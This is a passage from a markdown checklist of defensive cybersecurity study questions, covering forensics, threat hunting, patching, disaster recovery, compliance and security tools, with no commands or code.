- [ ] How do you communicate during an incident?

### Digital Forensics & Evidence
- [ ] What is digital forensics?
- [ ] What are forensics objectives?
- [ ] What are challenges in digital forensics?
- [ ] What are forensics domains?
- [ ] What is disk forensics?
- [ ] What is memory forensics?
- [ ] What is network forensics?
- [ ] What is application forensics?
- [ ] What are forensics tools and examples?
- [ ] What is Autopsy used for?
- [ ] What is Volatility used for?
- [ ] What is Wireshark used for?
- [ ] What is chain of custody?
- [ ] Why is chain of custody important?
- [ ] What must be documented in chain of custody?
- [ ] What makes evidence inadmissible?
- [ ] What is malware analysis?
- [ ] What is static analysis of malware?
- [ ] What is dynamic analysis of malware?
- [ ] What are static analysis tools?
- [ ] What are dynamic analysis tools?
- [ ] When should you use static vs dynamic analysis?
- [ ] What is a sandbox and types?
- [ ] What is process injection and how is it detected?
- [ ] What is reverse engineering?

### Threat Hunting & Proactive Defense
- [ ] What is threat hunting?
- [ ] Why is threat hunting important?
- [ ] What is the threat hunting process?
- [ ] What is a hunting hypothesis?
- [ ] What is dwell time and why does it matter?
- [ ] What are examples of threat hunts?
- [ ] What is network traffic analysis?
- [ ] What is PCAP and how is it analyzed?
- [ ] What is Wireshark and how is it used?
- [ ] What is Zeek and what does it do?
- [ ] What are indicators in network traffic?
- [ ] How do you detect command and control traffic?
- [ ] How do you detect data exfiltration?
- [ ] What is lateral movement detection?
- [ ] What are suspicious network behaviors?
- [ ] What are ransomware detection signs?
- [ ] What are ransomware behavioral indicators?
- [ ] How do you defend against ransomware?

### Hardening & Prevention
- [ ] What is security hardening?
- [ ] What is the hardening process?
- [ ] What are hardening best practices?
- [ ] What is patch management?
- [ ] Why is patching important?
- [ ] What is the patch lifecycle?
- [ ] How do you prioritize patches?
- [ ] What is the risk of not patching?
- [ ] What are critical security patches?
- [ ] What is Windows Update?
- [ ] What is WSUS?
- [ ] What is Linux patch management?
- [ ] What are common patches?
- [ ] What is the difference between OS and network hardening?
- [ ] What is application hardening?

### Business Continuity & Disaster Recovery
- [ ] What is business continuity?
- [ ] What is BCP?
- [ ] What is DRP?
- [ ] What is the difference between BCP and DRP?
- [ ] What is BIA?
- [ ] What is RTO?
- [ ] What is RPO?
- [ ] What is MTBF?
- [ ] What is MTTR?
- [ ] How do you calculate RTO and RPO?
- [ ] What are backup types?
- [ ] What is a hot standby?
- [ ] What is a warm standby?
- [ ] What is a cold standby?
- [ ] What are DR testing best practices?
- [ ] What is a DR exercise?

### Compliance & Legal
- [ ] What is security compliance?
- [ ] What are common compliance frameworks?
- [ ] What is PCI DSS?
- [ ] What is HIPAA?
- [ ] What is GDPR?
- [ ] What is SOC 2?
- [ ] What is ISO 27001?
- [ ] Why is compliance important?
- [ ] Why is compliance not enough for security?
- [ ] What is breach notification?
- [ ] What are breach notification requirements?
- [ ] What is evidence handling?
- [ ] What is legal admissibility of evidence?
- [ ] What is data privacy?
- [ ] What are data privacy regulations?

### Advanced Concepts
- [ ] What is zero-day defense?
- [ ] What are zero-day defense strategies?
- [ ] What is WAF?
- [ ] What is assumed breach mentality?
- [ ] What is threat-informed defense?
- [ ] What is security awareness training?
- [ ] What is phishing simulation?
- [ ] What are security metrics?
- [ ] How do you measure security effectiveness?
- [ ] What are KPIs for security?
- [ ] What is security ROI?
- [ ] What are emerging threats?
- [ ] What is ransomware?
- [ ] What are ransomware defense strategies?
- [ ] What is insider threat detection?
- [ ] What is continuous evolution in security?
- [ ] Why does historical knowledge matter?

### Tools & Technologies
- [ ] What is Splunk?
- [ ] What is Elasticsearch?
- [ ] What is Logstash?
- [ ] What is Kibana?
- [ ] What are other SIEM alternatives?
- [ ] What is Metasploit framework?
- [ ] What is CrowdStrike Falcon?
- [ ] What is Microsoft Sentinel?
- [ ] What is Snort?
- [ ] What is Suricata?
- [ ] What is Zeek?
- [ ] What is Windows Defender?
- [ ] What are endpoint security tools?

---

**Total Study Questions:** 400+ concepts to master

---